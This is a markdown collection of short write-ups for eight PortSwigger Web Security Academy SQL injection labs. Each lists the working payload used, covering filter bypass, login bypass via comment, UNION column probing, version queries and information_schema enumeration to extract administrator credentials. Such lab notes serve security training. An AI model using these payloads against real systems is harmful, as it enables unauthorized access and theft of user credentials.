# SQL Injection Write-ups (PortSwigger Web Security Academy)

## Lab 01: SQL Injection in WHERE Clause (Retrieving Hidden Data)
- **Payload:** `' OR 1=1--`
- **Summary:** Bypassed the `released = 1` filter to display hidden products.

## Lab 02: SQL Injection Allowing Login Bypass
- **Payload:** `administrator'--`
- **Summary:** Commented out the password check in the login query to access the administrator account.

## Lab 03: SQL Injection UNION Attack (Determining Number of Columns)
- **Payload:** `' ORDER BY 3--` & `' UNION SELECT NULL,NULL,NULL--`
- **Summary:** Identified 3 columns in the query using `ORDER BY` and confirmed with `NULL` values.

## Lab 04: SQL Injection UNION Attack (Finding a Column Containing Text)
- **Payload:** `' UNION SELECT NULL,'MAXR9h',NULL--`
- **Summary:** Found that the 2nd column accepts string data and retrieved the target string.
## Lab 05: SQL Injection UNION Attack (Retrieving Data from Other Tables)
- **Payload:** `' UNION SELECT username, password FROM users--`
- **Summary:** Retrieved administrator credentials from the `users` table and logged into the admin account.

## Lab 06: SQL Injection UNION Attack (Retrieving Multiple Values in a Single Column)
- **Payload:** `' UNION SELECT NULL,username||'~'||password FROM users--`
- **Summary:** Concatenated usernames and passwords into a single string-compatible column using `||`.

## Lab 07: SQL Injection Attack (Querying Database Type and Version on MySQL/Microsoft)
- **Payload:** `' UNION SELECT @@version,NULL%23`
- **Summary:** Identified the database version using `@@version` and URL-encoded `#` (`%23`) comment syntax for MySQL.

## Lab 08: SQL Injection Attack (Listing the Database Contents on Non-Oracle Databases)
- **Payloads:**
  - Tables: `' UNION SELECT table_name, NULL FROM information_schema.tables--`
  - Columns: `' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name='users_eprppr'--`
  - Data: `' UNION SELECT username_col, password_mttpes FROM users_eprppr--`
- **Summary:** Enumerated database tables and columns via `information_schema` to extract administrator credentials.
